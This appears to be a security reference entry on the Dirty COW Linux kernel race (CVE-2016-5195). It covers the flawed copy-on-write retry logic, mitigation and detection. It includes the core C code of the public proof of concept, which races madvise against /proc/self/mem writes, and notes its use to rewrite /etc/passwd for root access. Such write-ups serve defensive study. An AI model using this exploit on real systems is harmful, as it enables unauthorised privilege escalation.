# Dirty COW copy-on-write race (CVE-2016-5195)

> A race in the copy-on-write fault path lets an unprivileged process write through a read-only private mapping into the backing file's page cache.

## Mechanism

Dirty COW is a race condition in the Linux memory subsystem's copy-on-write (COW) handling of private, read-only mappings, in `mm/gup.c` (the `get_user_pages` machinery). The intended flow: a write fault on a private mapping triggers `faultin_page → handle_mm_fault`, COW logic runs (`do_wp_page`/`cow_user_page`) and produces a private writable copy.

!!! note
    The flaw is in the retry loop: after the kernel performs COW and returns `VM_FAULT_WRITE`, on a non-`VM_WRITE` VMA it *drops* the `FOLL_WRITE` requirement for the next retry, so `follow_page_pte` may satisfy the access by re-following the page as a *read*. If an attacker uses `madvise(MADV_DONTNEED)` to discard the just-created private COW copy in the race window, the retry re-follows the **original read-only page-cache page** — and the pending write (driven through `/proc/self/mem`, which bypasses the `VM_WRITE` mapping-permission check) lands directly on the file-backed page cache. Introduced in 2.6.22 (2007); fixed in 4.8.3 with a sticky `FOLL_COW` notion.

## Walkthrough

The canonical PoC uses two racing threads against a `MAP_PRIVATE`, read-only mapping of a target file:

```c
// 1. mmap the read-only target file PRIVATE + read-only
map = mmap(NULL, st.st_size, PROT_READ, MAP_PRIVATE, fd_of_target, 0);

// 2. Thread A: repeatedly discard the (private) COW page
void *madviseThread(void *arg) {
    for (i = 0; i < LOOPS; i++)
        madvise(map, 100, MADV_DONTNEED);
}

// 3. Thread B: repeatedly write the payload via /proc/self/mem
void *procselfmemThread(void *arg) {
    int f = open("/proc/self/mem", O_RDWR);
    for (i = 0; i < LOOPS; i++) {
        lseek(f, (uintptr_t) map, SEEK_SET);
        write(f, payload, strlen(payload));   // write through to the page
    }
}
```

When the `MADV_DONTNEED` lands between the COW break and the page-table write, the kernel re-follows the original read-only page-cache page and the write modifies the file content (e.g. rewriting `/etc/passwd` to add a root user). Expected result: an unprivileged user gains write access to a file they only have read access to → LPE to root.

## Mitigation

Fixed in kernels ≥ 4.8.3 (and vendor backports). The `/proc/self/mem` variant later motivated the related "Huge Dirty COW" hardening.

## Detection

Watch for unexpected modification of read-only system files and anomalous `madvise(MADV_DONTNEED)` + `/proc/self/mem` write loops.

## References

- [Dirty COW (CVE-2016-5195)](https://dirtycow.ninja/)
- [Dirty COW VulnerabilityDetails wiki](https://github.com/dirtycow/dirtycow.github.io/wiki/VulnerabilityDetails)
